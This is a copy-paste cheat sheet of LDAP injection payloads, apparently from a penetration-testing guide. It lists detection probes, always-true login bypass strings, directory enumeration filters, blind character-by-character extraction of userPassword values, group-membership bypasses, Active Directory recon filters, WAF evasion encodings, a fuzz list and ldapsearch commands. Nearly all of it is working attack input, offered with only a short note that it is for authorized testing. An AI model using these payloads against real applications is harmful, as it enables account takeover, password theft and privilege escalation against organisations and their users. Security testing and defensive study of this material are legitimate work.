# Payloads & Cheat Sheet

Copy-paste library, grouped by goal. Replace `‹…›`, escape your *candidate* metacharacters
(`\2a \28 \29 \5c \00`), and **count parentheses against the app's real template** before
firing (`04` §3). Legend: `★` high-signal · `⚑` gotcha.

---

## 0. Detection (send first, one at a time)

```
*                     ★ wildcard — more rows than a literal value = injectable
(                        unbalanced open paren → parse error / 500
)                        unbalanced close paren → parse error / 500
\                        bare backslash → escape mishandling
%00                      NUL — truncation probe
*)(uid=*                 TRUE branch
*)(uid=zz‹rand›          FALSE branch (pairs with the line above = boolean oracle)
admin)(&)                empty-AND absolute-true probe
```

## 1. Authentication / bind bypass

```
# username field (password = any non-empty value)
*)(uid=*))(|(uid=*                       ★ classic always-true (WSTG)
*)(uid=*))(|(cn=*                           cn variant
*)(|(uid=*                                  short OR branch
*                                           dual-wildcard (also put * in password)
admin)(&)                                    empty-AND
admin)(!(&(1=0                               NOT(AND(false)) — pass = q))
admin)(|(uid=*                               log in AS admin, OR away the password
admin)(cn=*))%00                             NUL-truncate the userPassword clause
admin))(|(uid=*                              extra-paren balance variant

# AD (identity attr is sAMAccountName / userPrincipalName, not uid)
*)(sAMAccountName=*))(|(sAMAccountName=*
*)(userPrincipalName=*))(|(userPrincipalName=*

# password field (username left literal)
*)(uid=*
*
```

## 2. Enumeration / information disclosure (in-band)

```
*                                        match-all in a (cn=‹…›) context
*)(objectClass=*                          list all object classes / widen
*)(objectClass=person)                    all person entries
*)(objectClass=user)                      AD users
*)(objectClass=inetOrgPerson)             OpenLDAP users
*)(uid=a*                                 users starting "a"
*)(mail=*@corp.com                        all corporate emails
*)(sAMAccountName=svc_*                    AD service accounts
*)(cn=*admin*                             admin-ish accounts
```

## 3. Attribute discovery (inject as `*)(‹ATTR›=*`)

```
userPassword  surname  name  cn  sn  objectClass  mail  givenName  commonName
# AD extras:
sAMAccountName  userPrincipalName  userAccountControl  memberOf
servicePrincipalName  description  displayName  manager
```
Example: `*)(userPassword=*` · `*)(description=*` · `*)(memberOf=*`

## 4. Blind char-by-char extraction

```
# wildcard narrowing (adjust entry selector + attribute)
admin*)(userPassword=a*
admin*)(userPassword=b*
...
admin*)(userPassword=‹confirmed-prefix›‹next-guess›*
admin*)(userPassword=‹full-value›           ⚑ no trailing * → termination test

# generic form
(&(sn=‹entry›)(‹attr›=‹prefix›*)

# OctetString (userPassword) byte matching
userPassword:2.5.13.18:=\4d                 first byte == 'M'
userPassword:2.5.13.18:=\4d\59              first two bytes == "MY"

# alphabet to iterate (escape * ( ) \ NUL as candidates)
a-z A-Z 0-9 _ @ { } - / ( ) ! " $ % = ^ [ ] : ;
```

## 5. Authorization / group-membership bypass

```
me)(memberOf=*
me)(|(memberOf=cn=admins,ou=groups,dc=x
me)(!(memberOf=cn=blocked,ou=groups,dc=x
# AD nested (transitive) membership:
me)(memberOf:1.2.840.113556.1.4.1941:=cn=Domain Admins,ou=groups,dc=x
```

## 6. Active Directory extensible-match

```
# bitwise AND (803) on userAccountControl flags
*)(userAccountControl:1.2.840.113556.1.4.803:=2       ACCOUNTDISABLE
*)(userAccountControl:1.2.840.113556.1.4.803:=32      PASSWD_NOTREQD family
*)(userAccountControl:1.2.840.113556.1.4.803:=65536   DONT_EXPIRE_PASSWORD
*)(userAccountControl:1.2.840.113556.1.4.803:=4194304 DONT_REQ_PREAUTH (AS-REP roast recon)
# bitwise OR (804)
*)(userAccountControl:1.2.840.113556.1.4.804:=18
# nested group chain (also a timing oracle)
*)(memberOf:1.2.840.113556.1.4.1941:=cn=‹group›,ou=groups,dc=x
# attribute-less extensible match (all attrs)
*)(:caseIgnoreMatch:=admin
```

## 7. DN injection (RFC 4514 — `*` is literal here)

```
admin,ou=admins,dc=x                      re-root RDN
x+uid=admin                               multi-valued RDN
admin\2cou=admins                         escaped-comma smuggle
```

## 8. WAF / blacklist bypass

```
\2a  \28  \29  \5c                        hex-escaped * ( ) \  (if app decodes escapes)
%252a → %2a → *                           double URL-encode
*)(uid=*))%00                             NUL truncate (native back-ends)
*)( UserPassword =*                        case/space in attribute name
*)(!(!(uid=*))                            OR via double-NOT (| filtered)
*)(sn~=admin                               ~= when = filtered
?q=*)(&q=uid=*))(|(uid=*                   parameter pollution split
```

## 9. Fuzz list (spray a param, watch for errors / row-count change)

```
*
*)
)(
(|
(&
*)(uid=*
*)(uid=*))(|(uid=*
admin)(&)
admin)(!(&(1=0
*))%00
\2a
*)(objectClass=*
```

## 10. ldapsearch confirmation (from a box with directory access)

```bash
# AUTHORIZED labs/engagements only. Shows how the filter actually behaves server-side.
ldapsearch -x -H ldap://‹host› -b "dc=example,dc=com" "(cn=*)"
ldapsearch -x -H ldap://‹host› -b "dc=example,dc=com" "(&(uid=*)(userPassword=*))"
# AD nested group:
ldapsearch -x -H ldap://‹dc› -D '‹user›@corp' -w '‹pass›' -b "dc=corp,dc=com" \
  "(memberOf:1.2.840.113556.1.4.1941:=cn=Domain Admins,cn=Users,dc=corp,dc=com)"
```

> Every string here is for authorized testing. Use your own test accounts, prove the
> ceiling with one entry, and escape candidate metacharacters so your own filter stays
> valid.
